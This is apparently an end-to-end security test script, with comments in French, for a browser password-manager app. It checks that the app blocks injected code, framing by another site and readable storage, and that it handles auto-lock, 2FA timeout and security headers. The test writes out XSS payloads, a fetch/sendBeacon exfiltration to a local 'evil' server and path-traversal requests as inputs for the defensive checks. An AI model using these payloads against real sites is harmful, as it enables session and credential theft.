/** Attaques courantes contre le site servi avec ses vrais en-têtes. Prérequis : npm run build */
import { mkdtemp } from 'node:fs/promises';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { createHmac } from 'node:crypto';
import { addAccount, chromium, createVault, finish, go, master, startServer, step } from './kit.mjs';

const url = 'http://localhost:8797/', stop = await startServer(8797, await mkdtemp(join(tmpdir(), 'kg-sec-')), 'cle-de-test-locale');
let hits = 0; const evil = createServer((q, r) => { hits++; r.setHeader('access-control-allow-origin', '*'); if (q.url === '/cadre') { r.setHeader('content-type', 'text/html'); r.end(`<iframe src="${url}"></iframe>`); } else r.end('window.pirate = 1'); }).listen(8798);
const b = await chromium.launch(), c = await b.newContext(); c.setDefaultTimeout(12000);
const p = await c.newPage(), errors = []; p.on('pageerror', e => errors.push(e.message)); p.on('console', m => { if (m.type() === 'error') errors.push(m.text()); });
const totpCode = (key, ms) => { const bits = [...key].map(x => 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567'.indexOf(x).toString(2).padStart(5, '0')).join(''), t = Buffer.alloc(8); t.writeBigUInt64BE(BigInt(Math.floor(ms / 30000)));
  const h = createHmac('sha1', Buffer.from(bits.match(/.{8}/g).map(x => parseInt(x, 2)))).update(t).digest(); return String((h.readUInt32BE(h[19] & 15) & 0x7fffffff) % 1e6).padStart(6, '0'); };
const pw = master(), secret = 'secret-bien-visible-42', must = (ok, m) => { if (!ok) throw new Error(m); };
await p.clock.install(); await p.goto(url);

await step('aucune erreur : les protections ne gênent pas l’application', async () => {
  await createVault(p, pw); await addAccount(p, { name: 'Service', url: 'https://service.example', username: 'moi@exemple.fr', password: secret });
  for (const x of ['dashboard', 'vault', 'generator', 'rotation', 'security', 'preferences']) { await go(p, x); await p.clock.runFor(300); }
  must(!errors.length, errors.join(' | '));
  must(await p.evaluate(() => crossOriginIsolated && !!navigator.serviceWorker), 'page non isolée');
});
await step('rien de lisible sur le disque', async () => {
  const dump = await p.evaluate(async () => { const db = await new Promise(ok => { const r = indexedDB.open('keyguard'); r.onsuccess = () => ok(r.result); }), out = [JSON.stringify({ ...localStorage }), document.cookie];
    for (const s of db.objectStoreNames) out.push(JSON.stringify(await new Promise(ok => { const r = db.transaction(s).objectStore(s).getAll(); r.onsuccess = () => ok(r.result); }))); db.close(); return out.join(); });
  must(dump.length > 1000, 'lecture vide'); for (const x of [secret, pw, 'moi@exemple.fr', 'service.example']) must(!dump.includes(x), `lisible : ${x}`);
});
await step('code injecté : bloqué de toutes les façons essayées', async () => {
  // Par défaut, l'outil de test s'autorise eval malgré la CSP : on se met à la place d'un vrai script de la page.
  const attack = async () => {
    const tried = {}, attempt = (n, f) => { try { f(); } catch { tried[n] = 'refusé'; } };
    attempt('innerHTML', () => { const d = document.createElement('div'); d.innerHTML = '<img src=x onerror="window.pirate=1">'; document.body.append(d); });
    attempt('eval', () => (0, eval)('window.pirate = 1')); attempt('Function', () => new Function('window.pirate = 1')());
    attempt('autre politique', () => trustedTypes.createPolicy('pirate', { createHTML: x => x }));
    try { await navigator.serviceWorker.register('/assets/pirate.js'); } catch (e) { tried.worker = e.name; }
    attempt('en ligne', () => { const s = document.createElement('script'); s.append('window.pirate = 1'); document.body.append(s); });
    attempt('distant', () => { const s = document.createElement('script'); s.src = 'http://localhost:8798/x.js'; document.body.append(s); });
    const a = document.createElement('a'); a.href = 'javascript:window.pirate=1'; document.body.append(a); a.click();
    await new Promise(ok => { const i = new Image(); i.onerror = ok; i.src = 'http://localhost:8798/image'; });
    return { tried, pirate: window.pirate, sent: await fetch('http://localhost:8798/vol?x=1').then(() => 'envoyé', () => 'bloqué'), beacon: navigator.sendBeacon('http://localhost:8798/vol', 'x') };
  };
  const cdp = await c.newCDPSession(p), r = await cdp.send('Runtime.evaluate', { expression: `(${attack})()`, awaitPromise: true, returnByValue: true, allowUnsafeEvalBlockedByCSP: false }); must(!r.exceptionDetails, JSON.stringify(r.exceptionDetails)); const got = r.result.value;
  await p.clock.runFor(500);
  must(got.tried.worker === 'TypeError', `worker : ${got.tried.worker}`); must(got.pirate === undefined, 'du code injecté s’est exécuté'); must(got.sent === 'bloqué' && hits === 0, `données sorties : ${hits}`);
  for (const n of ['innerHTML', 'eval', 'Function', 'autre politique', 'worker', 'distant']) must(got.tried[n], `non refusé : ${n}`);
});
await step('affichage dans le cadre d’un autre site : refusé', async () => {
  const q = await c.newPage(); await q.goto('http://localhost:8798/cadre'); await new Promise(ok => setTimeout(ok, 600));
  const f = q.frames()[1]; must(!f || !await f.locator('#root').count().catch(() => 0), 'page affichée dans un cadre'); await q.close();
});
await step('réveil après une veille : le premier geste verrouille', async () => {
  await go(p, 'vault'); await p.locator('.accounts button').first().waitFor();
  // L'horloge avance sans que les minuteries aient tourné, comme pendant une veille.
  await p.clock.pauseAt(new Date(await p.evaluate(() => Date.now()) + 1000));
  await p.clock.setSystemTime(new Date(await p.evaluate(() => Date.now()) + 6 * 60_000));
  await p.mouse.click(5, 5); await p.getByText('Bon retour').waitFor(); await p.clock.resume();
  must(!(await p.content()).includes(secret), 'secret encore dans la page');
});
await step('écran 2FA abandonné : la clé est oubliée', async () => {
  await p.getByLabel('Mot de passe maître', { exact: true }).fill(pw); await p.getByRole('button', { name: 'Déverrouiller' }).click(); await p.locator('.shell').waitFor(); await go(p, 'preferences');
  await p.getByRole('button', { name: 'Configurer', exact: true }).click(); const d = p.locator('dialog'); await d.locator('input').first().waitFor();
  const key = await d.locator('input[readonly]').inputValue();
  await d.locator('input[inputmode=numeric]').fill(totpCode(key, await p.evaluate(() => Date.now()))); 
  await d.locator('button[type=submit]').click(); await d.waitFor({ state: 'detached' });
  await p.reload(); await p.getByLabel('Mot de passe maître', { exact: true }).fill(pw); await p.getByRole('button', { name: 'Déverrouiller' }).click(); await p.getByText('Deuxième vérification').waitFor();
  await p.clock.runFor(2 * 60_000); must(await p.getByText('Deuxième vérification').count(), 'trop tôt');
  await p.clock.runFor(70_000); await p.getByText('Bon retour').waitFor();
});
await step('en-têtes sur chaque réponse, y compris les erreurs', async () => {
  for (const f of ['', 'sw.js', 'confidentialite.html', 'absent', 'api/v1/vaults/x', '../server/api.mjs', '%2e%2e/package.json']) { const r = await fetch(url + f); for (const h of ['content-security-policy', 'x-frame-options', 'x-content-type-options', 'cross-origin-embedder-policy']) must(r.headers.get(h), `${f} sans ${h}`); must(!/"scripts"|createApi/.test(await r.text()), `fichier interne servi : ${f}`); }
  const q = await c.newPage(), bad = []; q.on('console', m => m.type() === 'error' && bad.push(m.text())); await q.goto(`${url}confidentialite.html`); must(await q.evaluate(() => getComputedStyle(document.querySelector('main')).maxWidth) === '680px' && !bad.length, `page sans style ${bad}`); await q.close();
});
await b.close(); evil.closeAllConnections(); evil.close(); stop(); finish();
